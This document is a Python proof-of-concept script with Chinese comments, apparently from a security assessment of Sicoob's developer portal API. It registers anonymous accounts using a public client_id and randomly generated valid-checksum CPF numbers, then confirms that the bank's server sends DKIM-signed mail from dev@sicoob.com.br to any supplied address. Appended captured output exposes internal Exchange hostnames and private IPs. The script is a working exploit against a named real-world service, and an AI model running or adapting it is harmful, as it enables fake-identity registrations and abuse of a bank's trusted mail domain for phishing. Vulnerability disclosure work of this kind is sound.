#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Sicoob 开发者门户 /portal-developers/v2/usuarios 匿名注册 → 官方域邮件投递（复现脚本）
来源: task#35 / finding_id=1521

用途: 证明「匿名可把任意第三方邮箱写入账号 email 字段，且服务端随即以
      dev@sicoob.com.br（DKIM d=sicoob.com.br）向该邮箱真实投递品牌邮件」。
约束: 只向自己用 API 可控的临时邮箱（mail.tm）投递，禁止打真实客户邮箱。
判据: 步骤 1 拿 200 + _id；步骤 3 在 20s 内收到 from.address=dev@sicoob.com.br；
      步骤 4 的 RFC822 原文里 Return-Path / DKIM-Signature / Received 三件套齐全。
"""

import json
import random
import re
import string
import sys
import time

import requests

API = "https://api.sicoob.com.br/portal-developers/v2"
CID = "portal_developer_web"          # developers.sicoob.com.br SPA bundle 内的公开值，随版本轮换，现拉现用
MAILTM = "https://api.mail.tm"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

S = requests.Session()
S.trust_env = False                   # 不读系统代理: 代理页会造成假 200（本类第一误报源）
S.headers.update({"User-Agent": UA})


def gen_cpf():
    """生成一个 mod-11 校验位正确的 CPF（服务端只校验格式与唯一性）。"""
    d = [random.randint(0, 9) for _ in range(9)]
    for _ in range(2):
        s = sum(v * (len(d) + 1 - i) for i, v in enumerate(d))
        r = (s * 10) % 11
        d.append(0 if r >= 10 else r)
    return "".join(map(str, d))


def rand_word(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def mailtm_mailbox():
    """建一个可 API 读取的第三方邮箱，返回 (address, read_token)。"""
    doms = S.get(f"{MAILTM}/domains", timeout=20).json()
    domain = doms["hydra:member"][0]["domain"]
    address = f"sec-test-{rand_word(10)}@{domain}"
    password = "Pw-" + rand_word(16) + "!9"
    r = S.post(f"{MAILTM}/accounts", json={"address": address, "password": password}, timeout=20)
    if r.status_code not in (200, 201):
        sys.exit(f"[!] mail.tm 建箱失败 {r.status_code} {r.text[:200]}")
    r = S.post(f"{MAILTM}/token", json={"address": address, "password": password}, timeout=20)
    if r.status_code != 200:
        sys.exit(f"[!] mail.tm 取 token 失败 {r.status_code} {r.text[:200]}")
    return address, r.json()["token"]


def register(email, cpf):
    """匿名注册: 只带公共 client_id，零 Cookie / 零 JWT / 零验证码。"""
    body = {
        "nome": "SEC TEST MAILBOX",
        "email": email,
        "cpf": cpf,
        "telefone": "11999915375",
        "tipo": "FISICA",
    }
    r = S.post(f"{API}/usuarios",
               headers={"client_id": CID, "Content-Type": "application/json"},
               data=json.dumps(body), timeout=30)
    print(f"[1] POST /usuarios -> {r.status_code} {r.text[:300]}")
    return r


def wait_mail(token, timeout=120, interval=5):
    """轮询收件箱，等 dev@sicoob.com.br 发来的那封。"""
    hdr = {"Authorization": f"Bearer {token}"}
    t0 = time.time()
    while time.time() - t0 < timeout:
        r = S.get(f"{MAILTM}/messages", headers=hdr, timeout=20)
        if r.status_code == 200:
            for m in r.json().get("hydra:member", []):
                frm = (m.get("from") or {}).get("address", "")
                if frm.lower() == "dev@sicoob.com.br":
                    print(f"[3] 收到官方域邮件: from={frm} subject={m.get('subject')} id={m.get('id')}")
                    return m
        time.sleep(interval)
    return None


def dump_raw(token, msg_id, path="mail_raw.eml"):
    hdr = {"Authorization": f"Bearer {token}"}
    r = S.get(f"{MAILTM}/messages/{msg_id}/download", headers=hdr, timeout=30)
    raw = r.text
    open(path, "w", encoding="utf-8", errors="replace").write(raw)
    checks = {
        "Return-Path DEV@sicoob.com.br": bool(re.search(r"^Return-Path:\s*<.*sicoob\.com\.br>", raw, re.I | re.M)),
        "DKIM d=sicoob.com.br":          bool(re.search(r"^DKIM-Signature:.*d=sicoob\.com\.br", raw, re.I | re.M)),
        "Received mail.sicoob.com.br":   bool(re.search(r"^Received:.*mail\.sicoob\.com\.br", raw, re.I | re.M)),
    }
    print("[4] 原文判据:", checks, "->", path)
    for k, v in checks.items():
        print(f"    {'OK ' if v else 'MISS'} {k}")
    return checks


def main():
    email, token = mailtm_mailbox()
    print(f"[0] 第三方邮箱 {email}")
    cpf = gen_cpf()
    r = register(email, cpf)
    if r.status_code != 200 or '"_id"' not in r.text:
        sys.exit("[!] 注册未返回 _id: 接口可能已加固（校验码/邮箱验证），或 client_id 过期")
    msg = wait_mail(token)
    if not msg:
        sys.exit("[!] 120s 未收到 dev@sicoob.com.br 邮件: 不能判定成立（可能发信被拦/队列异常）")
    dump_raw(token, msg["id"], "mail_raw_terms.eml")


if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 实测回显（2026-11-14 04:34:00-04:34:20 UTC, task#35 / finding_id=1521）
#
# [1] POST https://api.sicoob.com.br/portal-developers/v2/usuarios
#     client_id: portal_developer_web
#     {"nome":"SEC TEST I55375 MAILBOX","email":"sec-test-i55375-<rand>@<mail.tm 域>",
#      "cpf":"<valid cpf>","telefone":"11999915375","tipo":"FISICA"}
#   -> 200 {"_id":"6af7e4c5d89d8e8ecf0f060a","email":"sec-test-...@...",
#           "cpf":"...","isSenhaCadastrada":false,...}
#
# [3] GET https://api.mail.tm/messages  (~20s)
#   -> [{"id":"6af7e4c8...",
#        "from":{"address":"dev@sicoob.com.br","name":"Sicoob For Dev"},
#        "subject":"Portal Developers - Termos de Uso",
#        "to":[{"address":"sec-test-..."}]}]
#
# [4] GET https://api.mail.tm/messages/<id>/download（RFC822 原文关键头）
#   Delivered-To: sec-test-...@<mail.tm 域>
#   Return-Path: <DEV@sicoob.com.br>
#   Received: from mail.sicoob.com.br ([177.53.253.171]) by in.mail.tm (Haraka/3.1.2) ...
#   DKIM-Signature: v=1; a=rsa-sha256; d=sicoob.com.br; s=selector3; c=relaxed/relaxed;
#                   h=from:subject:to:date:message-id; b=Jl/F8T1...（有效签名）
#   Received: from EXCP2005.SICOOB.com.br (10.210.104.218) by excp2000.sicoob.com.br
#             (10.210.229.209) with Microsoft SMTP Server (version=TLS1_2,...) id 15.1.2507.61
#   Received: from [127.0.0.1] (10.210.231.242) by excp2000.SICOOB.com.br (10.210.229.209)
#             with Microsoft SMTP Server id 15.1.2507.61 via Frontend Transport
#   From: Sicoob For Dev <dev@sicoob.com.br>
#   Subject: Portal Developers - Termos de Uso
#   Message-ID: <...@sicoob.com.br>
#
# 说明: 邮件头里的 10.210.104.218 / 10.210.229.209 / 10.210.231.242 与
#       EXCP2005.SICOOB.com.br / excp2000.sicoob.com.br 属内部 Exchange 拓扑泄露。
#       内部私网地址可保留作为证据，但在对外报告里按客户要求打码。
# ---------------------------------------------------------------------------